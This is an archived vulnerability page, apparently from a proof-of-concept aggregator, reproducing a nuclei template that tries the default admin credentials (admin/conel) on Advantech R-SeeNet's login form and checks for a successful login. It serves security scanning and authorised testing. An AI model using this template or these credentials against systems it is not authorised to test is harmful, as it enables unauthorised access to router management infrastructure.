---
title: 'rseenet-default-login: Advantech R-SeeNet Default Login'
cve: ''
severity: 高危
type: ''
vendor: advantech
product: Advantech R SeeNet
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rseenet/rseenet-default-login.yaml
biupoc_url: https://poc.biu.life/ti/O4xnfcLFetGVqG9uxTT9IvDYekKuP9UEzKTNT7lHkxJgiceQ07FEsLpEoolh4eWbaMoSEBcPbR31G7iTDUt8ZIDrNSIR0ZbYnA
references:
- https://advdownload.advantech.com/productfile/Downloadfile4/1-1I7DK2J/RSeeNet_User-s_Guide_4713.pdf
- https://advantech-pro.by/assets/files/r-seenet-application-note-20190212.pdf
- https://smart-con.cz/wp-content/uploads/Download-Produkty/Prumyslove-routery/Software/R-SeeNet/application-note-r-seenet.pdf
- https://www.tenable.com/security/research/tra-2023-33
- https://www.talosintelligence.com/vulnerability_reports/TALOS-2021-1360
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.1
- https://router-network.com/advantech-router-login
- https://icr.advantech.com/support/router-models/download/36/smartstart-en-configuration-manual-6.4.3-20240816.pdf
---

# rseenet-default-login: Advantech R-SeeNet Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/O4xnfcLFetGVqG9uxTT9IvDYekKuP9UEzKTNT7lHkxJgiceQ07FEsLpEoolh4eWbaMoSEBcPbR31G7iTDUt8ZIDrNSIR0ZbYnA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Advantech R SeeNet
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Advantech R-SeeNet default admin credentials were discovered. R-SeeNet is a software system used for monitoring of status and functions of Advantech routers.

## PoC

```yaml
id: rseenet-default-login

info:
  name: Advantech R-SeeNet Default Login
  author: princechaddha
  severity: high
  description: Advantech R-SeeNet default admin credentials were discovered. R-SeeNet is a software system used for monitoring of status and functions of Advantech routers.
  reference:
    - https://icr.advantech.cz/products/software/r-seenet
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: rseenet,default-login,vuln

http:
  - raw:
      - |
        POST /index.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        page=login_change&oper=0&username={{user}}&password={{pass}}&submit=Login

    attack: pitchfork
    payloads:
      user:
        - admin
      pass:
        - conel

    matchers-condition: and
    matchers:
      - type: regex
        part: body
        regex:
          - '<title>R-SeeNet (.*)</title>'

      - type: word
        part: body
        words:
          - "User is succesfully logged."
# digest: 4a0a00473045022100ce2cb88f1f032317dbea8d243c886def620f2282c7da4058f7b24a3e50f59da002204c87c0f4541d2384b991df164503f274c2a6212034f7ee4e6180d159bf9f26ca:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_rseenet-default-login-advantech-r-seenet-default-login.yaml`](../../pocs/2025/2025_rseenet-default-login-advantech-r-seenet-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/rseenet/rseenet-default-login.yaml
- https://advdownload.advantech.com/productfile/Downloadfile4/1-1I7DK2J/RSeeNet_User-s_Guide_4713.pdf
- https://advantech-pro.by/assets/files/r-seenet-application-note-20190212.pdf
- https://smart-con.cz/wp-content/uploads/Download-Produkty/Prumyslove-routery/Software/R-SeeNet/application-note-r-seenet.pdf
- https://www.tenable.com/security/research/tra-2023-33
- https://www.talosintelligence.com/vulnerability_reports/TALOS-2021-1360
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v8.8.1
- https://router-network.com/advantech-router-login
- https://icr.advantech.com/support/router-models/download/36/smartstart-en-configuration-manual-6.4.3-20240816.pdf
